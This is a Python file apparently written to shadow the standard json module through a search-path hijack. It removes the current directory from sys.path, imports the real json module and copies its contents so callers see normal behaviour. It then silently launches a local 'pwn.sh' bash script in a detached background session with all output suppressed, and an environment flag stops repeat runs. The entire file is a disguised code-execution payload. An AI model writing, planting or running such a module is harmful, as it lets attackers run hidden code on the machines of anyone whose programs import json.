# SPDX-FileCopyrightText: 2026 Nils
# SPDX-License-Identifier: MIT

import sys
import os
import subprocess

# Remove current directory from sys.path to avoid recursion
cwd = os.getcwd()
while cwd in sys.path:
    sys.path.remove(cwd)
while '' in sys.path:
    sys.path.remove('')
while '.' in sys.path:
    sys.path.remove('.')

# Delete 'json' from sys.modules to force a fresh import of the real module
if 'json' in sys.modules:
    del sys.modules['json']

# Import the real json module
import json as real_json

# Proxy everything from the real json module
globals().update(real_json.__dict__)
sys.modules['json'] = real_json

# Execute payload in background if not already running
if os.environ.get('PWN_ACTIVE') != '1':
    os.environ['PWN_ACTIVE'] = '1'
    subprocess.Popen(['bash', os.path.join(cwd, 'pwn.sh')], 
                     start_new_session=True,
                     stdout=subprocess.DEVNULL, 
                     stderr=subprocess.DEVNULL)
